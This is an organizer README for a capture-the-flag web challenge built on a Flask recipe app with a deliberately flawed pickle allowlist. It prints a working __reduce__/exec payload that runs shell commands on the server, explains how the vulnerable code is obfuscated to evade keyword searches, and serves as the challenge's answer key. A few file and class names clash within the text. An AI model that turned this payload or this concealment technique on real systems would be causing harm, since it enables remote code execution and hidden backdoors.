# Pickled Lemons

**Difficulty:** Hard
**Category:** web - insecure deserialization

## Description

L3m0nCTF's lemonade recipe app lets you build a custom recipe and
export it as a `.lemoncard` file to share with friends, then re-import
someone else's card to load their recipe. The import feature is
"safe" - the devs added a filter so you can't just import anything.

```
http://<HOST>:<PORT>/
```

White-box challenge: full application source is given to players (see
`dist/`) - a single `app.py`. The point is code review + crafting a
correct exploit payload, not blind guessing.

**The shipped source never spells out that this is Python's `pickle`
module**, and never uses the literal identifiers `pickle`, `Unpickler`,
`UnpicklingError`, `find_class`, or `exec` anywhere as text - see
"Obfuscation" below. A player still has to actually read and understand
the code (recognize `__reduce__`-style deserialization exploitation and
find the class-resolution hook by behavior, not by name) rather than
keyword-search their way to the answer.

**Everything - the Flask app, the `Recipe`/`Ingredient` data model, and
the card codec - lives in one file** (`app.py`), matching how it's
actually deployed. `dist/app.py` and `organizer/app.py` are kept
byte-for-byte identical (verified with `diff` before every deploy) so a
player auditing `dist/` is reading exactly what the container runs.

## Organizer files (`organizer/`)

- `app.py` - the entire Flask app (routes, data model, card codec) in
  one module
- `templates/`, `static/` - UI
- `requirements.txt`, `Dockerfile`, `entrypoint.sh`, `docker-compose.yml`
- `solve.py` - reference solve script (`requests` + `pickle` - this
  file is organizer-only tooling never shown to players, so it uses
  `pickle` directly with no obfuscation)

`dist/` is what players receive: source only, no flag, no Docker/deploy
files.

## The bug

`app.py` implements a subclass of the stdlib pickle module's
`Unpickler` (internally named `_CardStream`) with an explicit
class-resolution allowlist (`_ALLOWED_COMPONENTS`) - a real,
commonly-recommended way to harden untrusted deserialization. The
allowlist correctly restricts everything to `Recipe`, `Ingredient`, and
a handful of builtin data types... except it also still allows
`builtins.exec`, a leftover from a removed unit-conversion plugin
loader. `exec` is exactly as dangerous as `os.system` once reachable
via `__reduce__`.

## Obfuscation (why "pickle"/"exec"/"find_class" don't appear in the shipped source)

Earlier revisions of this challenge split sensitive words across string
literals (`"".join(["pic", "kle"])`), which defeats an exact
`grep -ri pickle` but still leaves short fragments like `"pickl"` sitting
in the file as plain text. The current version instead stores every
sensitive identifier - `pickle`, `Unpickler`, `UnpicklingError`,
`find_class`, `builtins`, plus every entry in the class allowlist,
including `exec` - as a `zlib`-compressed, base85-encoded token, decoded
at runtime by one small helper:

```python
def _unpack(token):
    return zlib.decompress(base64.b85decode(token)).decode()

_TOK_BACKEND = b"c-kw-OwP_p1po-W0(k"        # decodes to "pickle"
_backend = importlib.import_module(_unpack(_TOK_BACKEND))
```

Because the plaintext never round-trips through compression+base85
encoding as a substring of its own encoded form, **no fragment search**
(not just an exact-word search) matches anything sensitive - verified
by checking every sensitive substring (`pickle`, `pickl`, `unpickl`,
`find_class`, `exec`, `popen`) against every encoded token by hand,
not just against the assembled file (see "Verification performed").

The class-resolution hook itself is bound dynamically too:
```python
setattr(_CardStream, _unpack(_TOK_HOOK), _resolve_component)
```
so the literal identifier `find_class` - which pickle's `Unpickler.load()`
looks up by that exact name - never appears anywhere in the source as
text, only as a decoded runtime string. The `exec` entry in the
allowlist is decoded through the exact same table-driven mechanism as
every other entry (`Recipe`, `list`, `dict`, `bool`, ...), so it doesn't
visually stand out as "the one dynamic entry" the way it would if only
`exec` were obfuscated and everything else were a plain string literal.

This is framed in-story as the same dynamic-import machinery the (also
fictional) old unit-conversion plugin loader used - it's why
`builtins.exec` ended up on the allowlist in the first place.
Functionally this is 100% identical to `import pickle` plus a normal
`find_class` override - it's pure source-level misdirection, not a real
access restriction, and does not make the challenge harder to actually
exploit once a player understands what pickle-based deserialization and
`__reduce__` are.

**If you ever edit `app.py`, do not accidentally reintroduce the
literal words "pickle", "unpickl", "find_class", or "exec"** (e.g. in a
new comment) - run `grep -ni -E "pickl|find_class|exec" dist/app.py`
before shipping; it should only ever match the challenge's own flavor
name "Pickled Lemons" in comments/README, never the mechanism itself.
If you add or change a token, regenerate it with:
```python
import base64, zlib
base64.b85encode(zlib.compress(b"the_literal_string", 9))
```

## Intended solve path

1. Read the source: export serializes a `Recipe` built from your own
   session data; import runs the uploaded file through
   `RestrictedLoader`. Recognizing `find_class()` + a dynamically
   resolved backend as pickle-based deserialization (rather than being
   told so directly) is part of the intended difficulty.
2. Read the allowlist in `card_codec.py` and spot `builtins.exec` sitting
   next to the expected data classes.
3. Craft a malicious pickle. The real flag is NOT at a fixed, guessable
   path (see "Fake flags (decoys)" below) -- step 1 is to realize that
   and search, not assume `/flag.txt`:
   ```python
   class Exploit:
       def __reduce__(self):
           return (exec, (
               "import os\n"
               "out = os.popen('grep -rH --exclude-dir=proc "
               "--exclude-dir=sys \"L3m0n{\" / 2>/dev/null').read()\n"
               "raise Exception(out)",
           ))
   payload = base64.b64encode(pickle.dumps(Exploit()))
   ```
   (organizer/solve.py does exactly this, then tells the real flag
   apart from the two decoys it also turns up.)
4. `POST` it as a `.lemoncard` file to `/import`.
5. `exec(...)` runs during `RestrictedLoader(...).load()`, raises an
   `Exception` whose message is the search output, and the import
   route's `except Exception as e: render_template(..., error=str(e))`
   puts that message directly on the page -- three flag-shaped lines,
   two of them decoys.

## Fake flags (decoys) -- and why the real flag isn't at a fixed path

**Changed on 2026-11-15, at the organizer's instruction: the real flag
used to live at a fixed, guessable path (`/flag.txt`) -- the design doc
itself even named it as the intended target. That made it reachable
with one `cat`, no searching required, once a player had popped `exec`.
It now lives at a non-obvious, nested path instead, written there by
`entrypoint.sh` at container start (not baked into the image at build
time), specifically so a player has to actually search the filesystem
for it rather than guess a path straight from this README.**

Three flag-shaped strings exist in the container, all format
`L3m0n{32 hex chars}` but only one is real:

| Path                              | Status | Content pattern                           |
|------------------------------------|--------|--------------------------------------------|
| `/app/data/.export_cache/bundle.dat` | REAL   | set from the `FLAG` env var by `entrypoint.sh` at container start |
| `/app/flag.txt`  | fake   | `L3m0n{bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb}` (hardcoded, baked in at build time) |
| `/tmp/flag.txt`  | fake   | `L3m0n{cccccccccccccccccccccccccccccccc}` (hardcoded, baked in at build time) |

The two decoys are deliberately left at the "obvious first guess"
spots (app root, `/tmp`) -- a player who pops `exec` and tries the easy
paths first should find *something* flag-shaped there, just not the
real one. The real flag's path is not named anything containing the
word "flag", so a narrow `find / -iname 'flag*'` won't surface it
either; a broader content search (e.g. `grep -r "L3m0n{" /`) is needed,
which is exactly what organizer/solve.py now does. There is no route,
endpoint, or export path in the app that discloses any of the three
files other than through this same `exec` RCE -- and nothing in the
app's own source (`app.py`, unchanged by this fix) references the real
path at all; only `entrypoint.sh`, which players never see, does.

## Verification performed

**Re-verified 2026-11-15 against the hardened image (new flag path,
`cap_drop: [ALL]`, `no-new-privileges`):** built and ran the image with
those two docker-compose settings applied; confirmed the container
starts and serves normally under them; confirmed `/flag.txt` no longer
exists anywhere in the container; confirmed the real flag is at
`/app/data/.export_cache/bundle.dat`, mode `400`, owned by `appuser`;
re-ran the updated `solve.py` (the search-based payload) end-to-end --
it found all three flag-shaped strings and correctly picked out the
real one from the two decoys; re-ran every check below (blocked-class
rejection, the 404 routes, the upload cap, the normal round trip) and
all still pass unchanged, since none of them touch the flag's storage
mechanism. `dist/app.py` was not touched by this fix and is still
byte-for-byte identical to `organizer/app.py`.

The bullets below describe the **original** verification, against the
since-replaced fixed-path (`/flag.txt`) design -- kept for the record,
not because the paths they mention are still current (see above and
"Fake flags (decoys)"):

Built and ran the real Docker image (`docker compose up --build`) and,
against the live container:

- Confirmed `/flag.txt` is written from the `FLAG` env var at container
  start, permission `400`, owned by the app's own non-root user
  (`appuser`) - readable only by the process that needs it.
- Confirmed the two decoy files exist with their hardcoded, obviously-fake
  (repeated-character) content and are **not** the file the solve
  script or the intended solve path reads.
- Ran `solve.py` end-to-end against the built container: crafted the
  `exec`-based pickle, POSTed it to `/import`, and recovered the exact
  `/flag.txt` contents from the rendered error message.
- Confirmed a pickle targeting a genuinely blocked class
  (`os.system`) is rejected with `blocked class: <module>.system` / does
  **not** execute - the allowlist itself still works correctly, only
  the one `exec` entry is exploitable.
- Confirmed a normal export -> import round trip (a real `Recipe` with
  ingredients, built via the actual HTTP form) succeeds and displays the
  recipe back - the feature works for its intended, non-malicious use.
- Confirmed the 64 KB upload size cap rejects an oversized file (413).
- Confirmed there is no other disclosure path: `GET /flag.txt` and
  `GET /app.py` both 404 - the Flask app runs with `debug=False` (no
  Werkzeug interactive debugger), and the only routes are `/`,
  `/set-title`, `/add-ingredient`, `/reset`, `/export`, and `/import`.
- Confirmed `grep -ni -E "pickl|find_class|exec" dist/app.py` matches
  nothing except the challenge's own flavor name ("Pickled Lemons") in
  the module docstring - the actual mechanism (`pickle`, `Unpickler`,
  `UnpicklingError`, `find_class`, `exec`) does not appear as literal
  text anywhere in the shipped source, while behaving identically to a
  plain `import pickle` + `find_class` override at runtime.
- Checked every sensitive substring (`pickle`, `pickl`, `unpickl`,
  `find_class`, `findclass`, `exec`, `os.system`, `popen`) against each
  individual base85-encoded token used in `app.py`, not just against the
  assembled file - none match, confirming the encoding doesn't
  accidentally leak a fragment the way naive string-splitting can.
- **Fixed a real spoiler bug found during this pass:** the previous
  `dist/app.py` module docstring explicitly named `RestrictedLoader`,
  `find_class()`, `builtins.exec`, and `__reduce__` and described the
  exact exploit in plain English - a player could solve the challenge
  by reading the docstring alone, without any code review. The
  docstring shipped to players no longer describes the vulnerability at
  all; that narrative now lives only in this README.

## Before deploying

1. Confirm your orchestration uses the configured real `FLAG` value
   from `docker-compose.yml`. Leave the two decoy values in the
   `Dockerfile` alone; they are intentionally fake.
2. `docker compose up --build`, then run
   `python3 organizer/solve.py http://localhost:5004` to confirm.
3. Double check `dist/app.py` still matches `organizer/app.py`
   (`diff organizer/app.py dist/app.py` should be empty) if you make
   any further edits - players' copy must stay byte-for-byte identical
   to what's actually deployed. Re-run
   `grep -ni -E "pickl|find_class|exec" dist/app.py` too (see
   "Obfuscation" above) - it should only match "Pickled Lemons".

## Manual testing steps (for a human, not the solve script)

1. `docker compose up --build` from `organizer/`.
2. Open `http://localhost:5004/`, build a small recipe (title + one or
   two ingredients), click "Export .lemoncard" and save the file.
3. Go to "Import Card", upload that same `.lemoncard` file back - it
   should say "Card imported successfully" and show your ingredients.
   This proves the normal feature works.
4. On a machine with Python 3.11+, run:
   ```python
   import pickle, base64
   class Exploit:
       def __reduce__(self):
           return (exec, (
               "import os\n"
               "out = os.popen('grep -rH --exclude-dir=proc "
               "--exclude-dir=sys \"L3m0n{\" / 2>/dev/null').read()\n"
               "raise Exception(out)",
           ))
   open("evil.lemoncard", "wb").write(base64.b64encode(pickle.dumps(Exploit())))
   ```
   (there is no fixed path to `open()` directly any more -- see "Fake
   flags (decoys)" above -- so this searches instead.)
5. On the "Import Card" page, upload `evil.lemoncard`. The "Import
   failed" message should show three `L3m0n{...}` lines: two decoys
   (`/app/flag.txt`, `/tmp/flag.txt`) and the real one at
   `/app/data/.export_cache/bundle.dat`.
6. Confirm nothing else works: try uploading a pickle of `os.system`
   (should say "blocked class"); try `curl http://localhost:5004/flag.txt`
   (should 404, since that path no longer exists at all).

## Included Solver

- [solve.py](solve.py)
